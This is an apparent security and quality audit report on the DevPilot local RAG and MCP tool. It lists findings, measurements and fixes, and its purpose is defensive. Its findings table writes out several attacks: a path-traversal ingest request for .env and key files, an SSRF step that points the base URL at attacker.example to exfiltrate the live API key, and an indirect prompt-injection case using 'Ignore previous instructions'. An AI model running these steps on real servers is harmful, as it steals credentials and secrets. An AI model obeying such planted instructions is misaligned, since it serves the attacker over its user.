# DEVPILOT-V1-VERIFICATION-REPORT

**Audit ID:** `DEVPILOT-V1-VERIFICATION-01`  
**Target Repository:** `D:\projects\devpilot` (`v1.0.0`, `main` @ `d9a2269`)  
**Audit Mode:** Strictly read-only engineering, security, RAG, MCP, eval, and QA verification (zero source or test modifications; zero modifications to other repositories).  
**Final Recommendation:** **`NOT READY`** (for production or networked v1.0 release; **strong architectural foundation for a learning/portfolio project once the 4 Critical security & RAG isolation defects are fixed**).

---

## 1. Executive Summary

DevPilot `v1.0.0` has an unusually clean, framework-free Python 3.12 architecture (FastAPI, Pydantic v2, `httpx`, `psycopg` v3/`pgvector`, official `mcp` SDK `1.30.0`, vanilla ES2022 Workbench UI with `0` `innerHTML` sinks) and passes **`57/59` automated tests** (`2` skipped locally) when executed from the repository root.

However, independent end-to-end verification across all 8 audit phases uncovered **concrete, reproducible Critical and High defects** that prevent declaring `v1.0.0` ready without targeted remediation:

1. **Critical — Arbitrary Directory Ingestion & Secret Bypass (`POST /api/v1/ingest`):** Completely bypasses `WorkspaceToolbox` path-jailing and `is_sensitive_path()`, allowing absolute paths, UNC paths, `../../` traversal, and `extensions=[".env", ".pem", ".key"]` to index and retrieve secrets via `/api/v1/search`.
2. **Critical — Unauthenticated SSRF & Live API Key Exfiltration (`PUT /api/v1/settings`):** Any caller (or localhost DNS-rebinding page) can update `llm_base_url` to an attacker-controlled URL while retaining the server's `.env` `LLM_API_KEY`, causing DevPilot to send `x-goog-api-key` / `Authorization: Bearer` to the attacker's host.
3. **Critical — Cross-Workspace Vector Contamination & Stale Vectors:** `document_chunks` and `InMemoryVectorStore` have **no `workspace_id`** and **no deletion/pruning**; switching projects overwrites colliding relative paths (`README.md`) and leaks chunks across repositories, while deleted files remain permanently searchable (reproduced live).
4. **High — Tautological Offline Evaluation Suite (`app/evals/runner.py`):** Offline `grounding` discards retrieved RAG context and evaluates hardcoded hand-authored answers + `case.expected_cited_paths`, and offline `tool_use` replays hardcoded tool plans — inflating offline pass rate to `100.0%` without exercising real reasoning or grounding.
5. **High — Operational & Performance Gaps:** `POST /api/v1/evals/run` fails `4/12` when launched from a non-repo CWD (reproduced live); SSE `POST /api/v1/investigate/stream` closes its trace span before the agent executes; synchronous `psycopg.connect` (no pooling, no HNSW/IVFFlat index) and unbounded `chunker.py` (`11,000` chunks on `Tenvora`, timing out past `180s` during sequential embedding) block FastAPI's event loop.
6. **Blocked Live Checks (Explicitly Marked `UNVERIFIED`):** Docker Desktop was stopped (live PostgreSQL + `pgvector` container unverified locally) and `D:\projects\devpilot\.env` was absent (live Gemini/OpenAI API calls unverified).

---

## 2. Verified Architecture

| Layer | Modules Inspected | Verification Status | Key Architectural Notes |
|---|---|---|---|
| **Config & Runtime State** | `app/core/config.py`, `runtime_settings.py`, `workspaces.py`, `logging.py` | **PARTIALLY VERIFIED** | Clean `pydantic-settings`; however `WorkspaceManager` and `RuntimeSettingsStore` are unlocked process-global singletons (`@lru_cache`), breaking multi-worker/concurrent isolation. `model_copy(update=...)` bypasses Pydantic validators. |
| **LLM & Embeddings** | `app/services/llm_client.py`, `gemini_client.py`, `openai_client.py`, `app/retrieval/embeddings.py` | **PARTIALLY VERIFIED** | Clean `Protocol`-based provider abstraction + typed HTTP errors (`502`/`503`/`504`) + selective retry (`429`/`5xx`). Opens a fresh `httpx.AsyncClient` per request (no connection pool); live provider APIs `UNVERIFIED` (no `.env` key). |
| **RAG & Vector Store** | `app/retrieval/chunker.py`, `vector_store.py`, `rag_service.py` | **FAILED** | Line-aware chunking works, but lacks `workspace_id`, stale-vector pruning, incremental `content_hash` skip, file-size cap, `.gitignore` parsing, HNSW/IVFFlat index, connection pooling, and `ensure_schema()` on `/search`. |
| **MCP Server & Toolbox** | `app/mcp/tools.py`, `server.py`, `inspector.py` | **PARTIALLY VERIFIED** | Independent `stdio` MCP client handshake, discovery, error handling, and concurrent sessions **VERIFIED**. However `git_status_and_diff` and `search_docs` are missing from `server.py`, `python -m app.mcp.server` emits a `runpy` `RuntimeWarning`, and `inspector.py` took `18.7s` synchronously on `recon`. |
| **Agent & Memory** | `app/agents/investigator.py`, `tool_registry.py`, `memory.py`, `permissions.py` | **PARTIALLY VERIFIED** | Bounded ReAct loop (`HARD_MAX_STEPS=10`) and monotonic `ToolPermissionPolicy.narrow()` verified. Lacks duplicate-call loop detection, indirect prompt-injection framing, workspace-scoped sessions, and budget counting on repeated denied calls. |
| **Tracing & Web UI** | `app/core/tracing.py`, `app/main.py`, `app/web/{index.html,styles.css,app.js}` | **PARTIALLY VERIFIED** | `0` `innerHTML` sinks verified statically; `X-Trace-Id` works on non-streaming routes, **FAILED** on SSE `/investigate/stream` (trace closes before agent runs); zero browser/DOM tests for `app.js`. |

---

## 3. Feature Completeness Matrix

| Capability | Classification | Evidence | Key Gap / Risk |
|---|---|---|---|
| Structured LLM Q&A (`POST /api/v1/ask`) | **PARTIALLY VERIFIED** | `app/api/routes.py:66-92`, `tests/test_api.py` (11/11 pass via `MockTransport`) | Wire format verified; live Gemini/OpenAI API `UNVERIFIED` (no `.env`); no `max_length` on `question`/`project_context`. |
| Document Chunking & RAG Ingest | **FAILED** | `app/retrieval/chunker.py:146-216`, `app/api/routes.py:114-129` | Arbitrary path + `.env` ingestion bypass; no file-size cap; no `.gitignore`; no incremental skip; no stale-chunk deletion. |
| PostgreSQL + `pgvector` Storage | **UNVERIFIED** (live) / **FAILED** (design) | `app/retrieval/vector_store.py:142-226`, `tests/test_rag.py:345` (SKIPPED) | Docker stopped locally; no `workspace_id`, no HNSW/IVFFlat index, no pooling, sync `psycopg.connect` on async loop, `UndefinedTable` on `/search` before `/ingest`. |
| MCP `stdio` Server Interop | **VERIFIED** (4 tools) | Live `mcp.client.stdio` test (`2025-11-25`, 2 concurrent sessions) | `git_status_and_diff` and `search_docs` omitted from `app/mcp/server.py`; `runpy` warning on `stderr`. |
| Multi-Step Investigation Agent | **PARTIALLY VERIFIED** | `app/agents/investigator.py`, `tests/test_agent.py` (7/7 pass) | Scripted-LLM tests pass; no duplicate-call loop detection; denied calls bypass `executed_tool_calls` budget; no prompt-injection isolation. |
| Live SSE Streaming (`/investigate/stream`) | **PARTIALLY VERIFIED** | `app/api/routes.py:193-228`, `tests/test_ui_polish.py:87` | Streams events, but trace middleware closes span before agent executes and error handler leaks unsanitized `str(exc)`. |
| Workspace Picker & Project Intelligence | **PARTIALLY VERIFIED** | `app/core/workspaces.py`, `app/mcp/inspector.py`, live tests on `Tenvora`/`Groundwork`/`recon` | Accurate stack detection; process-global mutable active workspace races under concurrency; `18.7s` blocking scan on `recon`. |
| Runtime Settings (`GET`/`PUT /api/v1/settings`) | **FAILED** (Security) | `app/core/runtime_settings.py`, `app/api/routes.py:451-482` | Unauthenticated SSRF & live API key exfiltration via `llm_base_url`. |
| Tracing & Observability (`/api/v1/traces`) | **PARTIALLY VERIFIED** | `app/core/tracing.py`, `app/main.py:55-76` | Works on sync/JSON routes; broken lifecycle on SSE; fails to redact bare `sk-`/`AIza` keys in error bodies. |
| Evaluation Framework (`app/evals/`) | **PARTIALLY VERIFIED** / **FAILED** (Offline Tautology) | `app/evals/{dataset.json,metrics.py,runner.py}` | Offline `grounding` & `tool_use` are scripted/tautological; CWD-dependent (`4/12` fail from outside repo root); penalizes safe LLM refusal on `.env`. |
| Web Workbench UI (`app/web/`) | **PARTIALLY VERIFIED** | `app/web/*`, `tests/test_web_ui.py` (3/3 pass) | Zero `innerHTML` sinks verified; zero runtime browser/DOM/JS tests (`41 KB` `app.js` untested at runtime). |
| Hybrid Search (BM25 + Vector) | **NOT IMPLEMENTED** | `app/retrieval/vector_store.py:84-145` | Pure dense cosine search only; exact-identifier query on `recon` missed `common/security.py` in top-3. |
| Authentication / CORS / Rate Limiting | **NOT IMPLEMENTED** | `app/main.py:44-118` | Zero auth, zero `TrustedHostMiddleware`/Origin checks (localhost DNS rebinding risk), zero rate limiting. |

---

## 4. Security Findings (Ranked by Severity)

> **Boundary Clarification:** `WorkspaceToolbox.resolve_safe_path()` (`app/mcp/tools.py:170-205`) is **application-level path validation in Python, NOT OS-level sandboxing**. All file reads and `git` subprocesses run with the full OS privileges of the server process.

| ID | Severity | Finding & Evidence | Reproduction / Impact | Recommended Resolution |
|---|---|---|---|---|
| **SEC-01** | **Critical** | **Arbitrary Directory Read & Secret Ingestion Bypass on `POST /api/v1/ingest`** (`app/api/routes.py:114-129`, `app/retrieval/chunker.py:147-216`) | Send `POST /api/v1/ingest` with `{"directory": "..", "extensions": [".env", ".pem", ".key"]}` or an absolute/UNC path (`C:\Users\...`, `\\host\share`). `chunker.py` skips `is_sensitive_path()` and symlink checks; secrets are indexed and readable via `POST /api/v1/search`. | Route all `ingest` paths through `WorkspaceToolbox.resolve_safe_path()`, enforce `is_sensitive_path()` + symlink resolution on every file in `chunker.py`, and forbid `.env`/`.pem`/`.key` extensions even when explicitly requested. |
| **SEC-02** | **Critical** | **Unauthenticated SSRF & Live API Key Exfiltration via `PUT /api/v1/settings`** (`app/api/routes.py:463-482`, `app/core/runtime_settings.py:30-55`, `app/services/gemini_client.py:165-173`, `openai_client.py:118-123`) | Send `PUT /api/v1/settings` with `{"llm_base_url": "https://attacker.example"}` (omitting `llm_api_key` retains `.env`'s live key), then call `/api/v1/ask`. Server sends `x-goog-api-key` or `Authorization: Bearer <real_key>` to attacker, or hits internal metadata IPs (`169.254.169.254`) and reflects 240 chars of response in HTTP 502. | Validate `llm_base_url` against an explicit HTTPS/localhost allowlist (block link-local/private metadata IPs); clear stored `.env` key whenever `llm_base_url` changes; gate `/api/v1/settings` behind a local session token/auth. |
| **SEC-03** | **High** | **Zero Authentication, Host Validation, or CSRF/Origin Protection (Localhost DNS Rebinding)** (`app/main.py:44-118`) | Binding to `0.0.0.0` exposes all APIs to the LAN; even on `127.0.0.1`, missing `TrustedHostMiddleware` / `Origin` validation allows DNS rebinding from any visited browser page to call `PUT /api/v1/settings` or `POST /api/v1/ingest`. | Add `TrustedHostMiddleware` (`127.0.0.1`, `localhost`), strict `Origin` check on mutating routes, and an optional bearer token (`DEVPILOT_API_TOKEN`) required whenever bound to non-loopback interfaces. |
| **SEC-04** | **High** | **Indirect Prompt Injection via Repo Files, READMEs & RAG Chunks** (`app/agents/investigator.py:28-41, 201-208`, `app/retrieval/rag_service.py:72-84`, `app/mcp/inspector.py:349-364`) | A malicious `README.md` or source comment containing `"Ignore previous instructions..."` is injected verbatim into prompts and tool observations with no untrusted-data delimiters or anti-injection system instructions. | Wrap all retrieved chunks and tool observations in explicit untrusted-data tags (e.g., `<untrusted_repo_content>`) and instruct the model never to follow directives found inside repository content. |
| **SEC-05** | **High** | **Sensitive File & Windows Edge-Case Bypasses** (`app/mcp/tools.py:122-133, 223-233, 336-345, 454-510`) | (a) `list_files`/`search_code` check `is_sensitive_path` on the **unresolved** symlink name (`notes.txt -> .env` leaks lines); (b) Windows NTFS Alternate Data Streams (`.env::$DATA`) bypass exact/suffix checks; (c) `id_rsa`, `*.pfx`, `*.p12`, `credentials.json`, `appsettings.Development.json`, `.npmrc`, `.pypirc`, `*.env` are not blocked; (d) `git_status_and_diff` honors untrusted repo `.git/config` hooks (`core.fsmonitor`, `diff.external`). | Resolve symlinks before `is_sensitive_path()`; reject `:` in relative path components on Windows; expand sensitive-file patterns; pass `-c core.fsmonitor=false -c diff.external=` (or `--no-ext-diff`) to `git` and filter sensitive paths from diff output. |
| **SEC-06** | **Medium** | **Incomplete Secret Redaction in Traces & SSE Errors** (`app/core/tracing.py:19-23`, `app/api/routes.py:213-215`, `app/agents/tool_registry.py:244`) | Upstream error bodies containing bare `sk-...`, `sk-proj-...`, `AIza...`, or `"Invalid API key: sk-..."` bypass `_SECRET_PATTERNS`; SSE generic exception handler emits unsanitized `str(exc)`. | Add bare token-prefix regexes (`sk-[A-Za-z0-9_-]{16,}`, `AIza[0-9A-Za-z_-]{20,}`) to `sanitize_detail()` and sanitize SSE error strings + `result_preview`. |
| **SEC-07** | **Medium** | **Unbounded Inputs & Resource Exhaustion (DoS)** (`app/api/schemas.py`, `app/retrieval/chunker.py:173`, `app/agents/memory.py:42`, `app/mcp/tools.py:351`) | Missing `max_length` on `question`/`project_context`/`query`; `chunker.py` reads arbitrarily large files with zero byte cap; `search_code` reads full file bytes before checking the 512 KB cap; `ConversationStore._sessions` has no max-session cap or TTL. | Add Pydantic `max_length` caps, `stat().st_size` pre-read caps in `chunker.py` & `search_code`, `max_files`/`max_chunks` ingest caps, and LRU/TTL eviction on `ConversationStore`. |
| **SEC-08** | **Medium** | **Process-Global Mutable State Race Conditions** (`app/core/workspaces.py:36, 94`, `app/core/runtime_settings.py:22, 61`) | Concurrent `POST /api/v1/workspaces/select` or `PUT /api/v1/settings` mutates global state mid-flight for other concurrent requests; `ConversationSession` has no workspace binding, leaking prior repo context across switches. | Scope `workspace` per request/session (or pass `workspace` explicitly on API calls), lock state mutations, and bind `ConversationSession` to `workspace_path`. |

---

## 5. RAG Quality Findings

1. **Cross-Workspace Contamination — `FAILED` (Critical):** `document_chunks` (`vector_store.py:159-171`) and `InMemoryVectorStore` (`vector_store.py:72, 80`) key on `(source_path, chunk_index)` with **no `workspace_id`**. Switching workspaces and ingesting overwrites colliding paths (`README.md`, `package.json`) and leaks non-colliding chunks from Workspace A into Workspace B.
2. **Stale Vectors on Deleted/Renamed/Shrunk Files — `FAILED` (High, Live-Reproduced):** Re-ingesting a fixture after deleting `beta.py` confirmed **`after_delete_beta_still_in_store = True`** (`verify_devpilot_live.py`). Shrinking a 5-chunk file to 2 chunks also leaves orphan chunks `2, 3, 4` permanently.
3. **No Incremental Indexing — `NOT IMPLEMENTED` (High):** `content_hash` (SHA-256) is computed and stored (`chunker.py:114`, `vector_store.py:124`) but **never compared**; every re-ingest sequentially re-embeds every single chunk (`rag_service.py:37-42`).
4. **No `.gitignore` Parsing & Unbounded File Size — `PARTIALLY VERIFIED` (High):** `chunker.py` ignores only hardcoded `DEFAULT_IGNORED_DIRS` (missing `dist`, `build`, `.next`, `target`, `coverage`, `vendor`) and reads huge `.json`/lockfiles into RAM (`Tenvora` full-repo chunking generated **`11,000` chunks** across `557` files, timing out past `180s` during sequential embedding).
5. **Citation Grounding & Relevance Threshold — `PARTIALLY VERIFIED` (Medium):** Verified `100%` of sampled citations on `Tenvora`, `Groundwork`, and `recon` pointed to real files and valid 1-based line ranges, **but** `build_grounded_context()` (`rag_service.py:61-95`) attaches all `top_k` chunks with **no minimum similarity threshold** even if scores are near zero.
6. **Hybrid Search Evaluation (Recommendation):** **YES — hybrid search (`tsvector`/BM25 + `pgvector` cosine via Reciprocal Rank Fusion) would materially improve code retrieval.** Live validation on `recon` querying `"validate_target_url SSRF redaction"` with pure vector cosine similarity missed `common/security.py` in top-3 (returning `orchestrator.py` and `openapi.py` instead). Codebases rely heavily on exact function/class/error identifiers where lexical BM25/FTS dramatically outperforms pure dense vectors.

---

## 6. MCP Interoperability Results

Verified live via an independent MCP Python client (`mcp.client.stdio.stdio_client` + `ClientSession`) spawning `D:\projects\devpilot\.venv\Scripts\python.exe -m app.mcp.server`:

| Check | Status | Measured Result / Evidence |
|---|---|---|
| Protocol handshake (`initialize`) | **VERIFIED** | `server_name="devpilot"`, `protocol_version="2025-11-25"`, `7,237.7 ms` (includes cold Python venv startup) |
| Tool discovery (`list_tools`) | **PARTIALLY VERIFIED** | Returned 4 tools: `list_files`, `project_overview`, `read_file`, `search_code` (**`git_status_and_diff` and `search_docs` are NOT exposed in `app/mcp/server.py`**) |
| Valid invocation (`project_overview`) | **VERIFIED** | `isError=False`, `37.0 ms` |
| Path traversal (`read_file("../outside.txt")`) | **VERIFIED** | `isError=True`, `"Error executing tool read_file: Path escapes workspace root: ../outside.txt"` |
| Secret block (`read_file(".env")`) | **VERIFIED** | `isError=True`, `"Error executing tool read_file: Access to sensitive file is blocked: .env"` |
| Missing required arg (`read_file({})`) | **VERIFIED** | `isError=True`, Pydantic validation error (`path: Field required`) |
| Concurrent sessions (2 parallel `stdio` clients) | **VERIFIED** | Both completed `list_files` cleanly (`7,071.7 ms` total) |
| Clean `stderr` / transport hygiene | **FAILED** (Low) | `python -m app.mcp.server` emits `RuntimeWarning: 'app.mcp.server' found in sys.modules...` on `stderr` due to eager import in `app/mcp/__init__.py` |

---

## 7. Agent Reliability Results

- **Verified:** Bounded `max_steps` (`HARD_MAX_STEPS=10`), `ToolSecurityError` recovery, `ToolPermissionPolicy.narrow()` monotonicity, per-tool `asyncio.wait_for` timeout (`10s`), and multi-turn `ConversationStore` text persistence.
- **Confirmed Gaps:**
  1. **No duplicate-call loop detection** (`app/agents/investigator.py:141-267`): Model can repeat identical `(tool, args)` calls until limits hit.
  2. **Denied-tool budget bypass** (`app/agents/investigator.py:232-233`): Repeated `ToolPermissionError` calls do not increment `executed_tool_calls`.
  3. **Background thread leak on timeout** (`app/agents/tool_registry.py:224-227, 290-330`): `asyncio.wait_for` cancels the awaitable, not the `asyncio.to_thread` worker thread; `git_status_and_diff` can run up to `3 × 5s = 15s` (exceeding the `10s` tool timeout).
  4. **SSE trace lifecycle bug** (`app/main.py:55-76`, `app/api/routes.py:193-228`): Middleware finishes and stores `RequestTrace` before the SSE generator runs the agent.
  5. **Malformed OpenAI tool args abort entire run** (`app/services/openai_client.py:242-254`): Raises HTTP 502 instead of feeding a recoverable tool-arg error back to the agent.

---

## 8. Evaluation Framework Assessment (`app/evals/*`)

- **All 12 Golden Cases Audited (`app/evals/dataset.json:1-98`):** 4 `retrieval`, 4 `tool_use`, 4 `grounding` — all targeting DevPilot's own `docs/day*.md`.
- **Metric Definitions & Bugs (`app/evals/metrics.py`):**
  - `recall_at_k` (`hits / len(expected_paths)`, `1.0` if empty), `mrr` (`1 / rank` of first match, `1.0` if empty), `hit_rate` (`1.0` if `recall > 0` else `0.0`). **Bug (`L183-190`):** Partial multi-doc recall sets `passed=False` with `reasons=[]`.
  - `tool_precision` (`|called ∩ expected| / |called|`), `tool_recall` (`hits / len(expected)`), `invalid_tool_rate` (`invalid / len(called)`). **Gap (`L224`):** `passed` ignores `tool_precision` (extra unnecessary valid tools still pass).
  - `security_block_rate` (binary `1.0` if any `ToolSecurityError`/`ToolPermissionError` appears in `result_preview`). **Two Bugs:** (1) Not a rate — 1 blocked + 1 unblocked leak still scores `1.0`; (2) **Penalizes a safe live LLM that refuses to call `read_file(".env")`** (`tool_trace` empty → `0.0` → FAIL).
  - `citation_coverage` (`valid_existing_files / len(cited_paths)`). **Bug (`L238-274`):** Never checks `case.expected_cited_paths` or line-number validity (`[README.md:99999]` scores `1.0`).
  - `grounding_score` (case-insensitive substring match). **Negation Blindness:** `"DevPilot does not use LangChain"` triggers `forbidden_hallucinations: ["LangChain"]` → `0.0`!
- **Tautological Offline Mode (`app/evals/runner.py:136-195, 285-293`) — `FAILED` (High):**
  - Offline `grounding` discards `grounded_ctx` and scores hardcoded strings (`_offline_grounding_answer`) + `list(case.expected_cited_paths)`.
  - Offline `tool_use` replays hardcoded `_offline_tool_plan(case.id)`.
  - **CWD Bug (Live-Reproduced):** Running `POST /api/v1/evals/run` from outside `D:\projects\devpilot` fails `4/12` (`test_web_ui.py:41`), and `routes.py:310` ignores `workspace_manager.active_workspace`.

---

## 9. Real-World Repository Validation Results (Read-Only)

Tested read-only against `D:\projects\Tenvora`, `D:\projects\Groundwork`, and `D:\projects\recon` (zero files modified in those repos; temporary staleness fixture run in OS `tempfile.TemporaryDirectory`):

| Target Repo | `inspect_workspace` Latency | Detected Stack & Integrations | Repo Stats (Files / Src / Test / Docs) | Full-Repo Chunking | Bounded RAG Ingest & Search | Citation Accuracy (Top-3) |
|---|---|---|---|---|---|---|
| **Tenvora** (`main`) | `5,928.39 ms` | `.NET/C#`, `Flutter/Dart`, `React`, `TS`, `PostgreSQL`, `Playwright`, `Docker`, `GHA`, `Vitest`, `xUnit` | `797` / `407` / `128` / `41` | `557` files → **`11,000` chunks** (`4,735 ms`; full-repo ingest timed out `>180s`) | `docs/` (`10` files, `270` chunks): `2,050 ms`, search `200.9 ms`, `17.37 MB` peak | **3/3 valid files & line ranges** (`BACKEND_SIMPLIFICATION_AUDIT.md:14-16`, `ARCHITECTURE.md:74`) |
| **Groundwork** (`main`) | `1,836.42 ms` | `.NET/C#`, `React`, `TS`, `Vite`, `Playwright`, `GHA`, `Vitest`, `xUnit` | `214` / `77` / `17` / `8` | `89` files → `2,206` chunks (`954 ms`) | `docs/` (`4` files, `71` chunks): `607.7 ms`, search `42.65 ms`, `3.02 MB` peak | **3/3 valid files & line ranges** (`PRIVACY_MODEL.md:36-37`, `ARCHITECTURE.md:46-58`) |
| **recon** (`main`) | **`18,698.45 ms`** | `FastAPI`, `Playwright`, `Pydantic`, `Python`, `Docker`, `GHA`, `Pytest` | `276` / `96` / `31` / `49` | `216` files → `1,384` chunks (`2,762 ms`) | `recon/` (`56` files, `732` chunks): `5,332 ms`, search `559.7 ms`, `8.23 MB` peak | **3/3 valid files & line ranges**, but missed `common/security.py` for `"validate_target_url SSRF redaction"` |

- **Live LLM Architecture Q&A / Multi-File Tracing:** **`UNVERIFIED`** (`D:\projects\devpilot\.env` does not exist; no live LLM API key configured on this host).
- **Change & Deletion Fixture Test:** Modified `alpha.py` updated on re-ingest (`modified_alpha_updated_content = True`), **but** deleted `beta.py` remained searchable (**`after_delete_beta_still_in_store = True`** — `FAILED`).

---

## 10. Integration and Performance Measurements

- **PostgreSQL + `pgvector` Live Integration:** **`UNVERIFIED`** locally (Docker Desktop daemon stopped: `open //./pipe/dockerDesktopLinuxEngine: The system cannot find the file specified`; `DEVPILOT_TEST_DATABASE_URL` unset). Code inspection confirmed: no Alembic migrations, no HNSW/IVFFlat index, no connection pooling (`psycopg.connect` per call), sync blocking calls on async loop, `UndefinedTable` on `/search` before `/ingest`, and `DataError` on dimension change (`768` vs `1536`).
- **Measured Local Latencies (Windows 11, Python `3.12.10`, `TestClient` against `devpilot`):**
  - `GET /health`: **`23.10 ms`** (`200 OK`)
  - `GET /api/v1/workspaces/report` (`devpilot`, 62 files): **`739.12 ms`** (`200 OK`)
  - `GET /api/v1/workspaces/report` (`Tenvora`, 797 files): **`5,928.39 ms`**
  - `GET /api/v1/workspaces/report` (`recon`, 276 files): **`18,698.45 ms`** (redundant full-tree walks + unignored directories)
  - MCP `stdio` cold handshake: **`7,237.70 ms`**; warm `project_overview`: **`37.00 ms`**

---

## 11. Test Coverage & Skipped Tests

- **Executed Suite (`D:\projects\devpilot` root):** **`57 passed, 2 skipped, 0 failed`** (`23.28s`).
- **Executed Suite (from external CWD `D:\projects\Groundwork`):** **`56 passed, 1 failed, 2 skipped`** (`19.34s`) — `test_evals_run_offline_endpoint_returns_100_percent_pass` failed (`assert 4 == 12`) due to CWD dependence.
- **Both Skipped Tests Investigated Individually:**
  1. `tests/test_rag.py:345` (`test_pgvector_store_live_postgres_integration`): Skipped because `DEVPILOT_TEST_DATABASE_URL` is unset (Docker Desktop stopped). Real PostgreSQL DDL, `vector(N)` casts, `ON CONFLICT`, and `<=>` operator are unverified locally.
  2. `tests/test_mcp.py:204` (`test_security_blocks_symlink_escaping_workspace`): Skipped because Windows unprivileged `os.symlink` raises `[WinError 1314]`. Symlink escape defense is unverified on standard Windows hosts.
- **Major Missing Test Categories:** Real MCP `stdio` subprocess handshake tests; `app/web/app.js` runtime/Playwright UI tests (`41 KB` JS has `0%` runtime coverage); SSRF & API-key exfiltration tests on `PUT /api/v1/settings`; `POST /api/v1/ingest` traversal/secret-rejection tests; concurrency tests for `WorkspaceManager`/`RuntimeSettingsStore`; SSE mid-stream error & trace-lifecycle tests; `OpenAICompatibleLLMClient` retry/malformed-arg tests; `PgVectorStore` dimension-mismatch & `UndefinedTable` tests.

---

## 12. Missing Capabilities

1. **Workspace-scoped RAG + Incremental `content_hash` skip + Stale-vector pruning.**
2. **Hybrid Search** (`pgvector` cosine + PostgreSQL `tsvector` / BM25 with RRF fusion).
3. **`.gitignore`-aware file walking** and per-file size caps across `chunker.py`, `tools.py`, and `inspector.py`.
4. **Localhost security posture** (`TrustedHostMiddleware`, `Origin` validation, `llm_base_url` SSRF guard, optional bearer auth).
5. **MCP tool parity** (`git_status_and_diff` and `search_docs` in `app/mcp/server.py`) and clean `stderr`.
6. **Non-tautological eval runner** (clearly separating unit-tested harness math from live LLM evaluation, plus multi-doc and abstention/prompt-injection cases).
7. **Persistent local storage (SQLite)** for `ConversationStore` and `TraceStore` when running without Docker.

---

## 13. Recommended Improvements (Ranked by Impact)

| Priority | Action | Impact |
|---|---|---|
| **P0-1** | Lock down `POST /api/v1/ingest` (`resolve_safe_path` + `is_sensitive_path` + file-size cap) and fix `PUT /api/v1/settings` SSRF/key exfiltration (`llm_base_url` allowlist + clear `.env` key on base URL change + `TrustedHostMiddleware`). | Eliminates both Critical security vulnerabilities (`SEC-01`, `SEC-02`, `SEC-03`). |
| **P0-2** | Add `workspace_id` partitioning, stale-chunk deletion, incremental `content_hash` skip, `ensure_schema()` on startup, and `.gitignore` + lockfile filtering to RAG. | Eliminates cross-repo data leaks, ghost vectors, and `>180s` full-repo indexing timeouts. |
| **P1-3** | Fix SSE `TraceStore` lifecycle (close trace inside `event_stream()` `finally`), add bare `sk-`/`AIza` key redaction, fix `is_sensitive_path` symlink/ADS/pattern gaps, and add untrusted-content delimiters for indirect prompt injection. | Makes observability accurate and hardens security boundaries honestly. |
| **P1-4** | Fix `EvaluationRunner` CWD bug (`Path(__file__).resolve().parents[2]`), fix `security_block_rate` (allow safe LLM refusal!), check `expected_cited_paths`, and separate deterministic harness tests from real LLM evals. | Makes evaluation metrics trustworthy and CWD-independent. |
| **P2-5** | Add `AsyncConnectionPool` + HNSW index to `PgVectorStore`, offload blocking `os.walk` via `asyncio.to_thread`, eliminate double tree-walks in `inspector.py` (`18.7s` → `<1s`), and add hybrid lexical+vector search. | Delivers genuine production performance and accurate code-identifier retrieval. |
| **P2-6** | Expose `git_status_and_diff` in `app/mcp/server.py`, fix `runpy` `RuntimeWarning`, add duplicate-tool loop detection, and add Playwright smoke tests for `app/web/app.js`. | Closes MCP/Agent parity and UI test coverage gaps. |

---

## 14. Release Readiness Assessment

### Final Recommendation: **`NOT READY`**

DevPilot `v1.0.0` is an **impressive 7-day engineering build** with clean separation of concerns, zero framework bloat, and genuine MCP `stdio` interoperability — **but it is `NOT READY` to be presented as a production-hardened `v1.0`** until the **Critical security defects** (`POST /api/v1/ingest` arbitrary path/secret bypass, `PUT /api/v1/settings` SSRF & API-key exfiltration) and **Critical RAG isolation defects** (cross-workspace chunk contamination & stale-vector retention) are resolved and verified against a live PostgreSQL `pgvector` instance.

Addressing **P0-1** and **P0-2** (plus **P1-3** and **P1-4**) is surgical (no architecture rewrite needed) and will bring DevPilot cleanly to **`READY`** for both portfolio presentation and daily local engineering use.
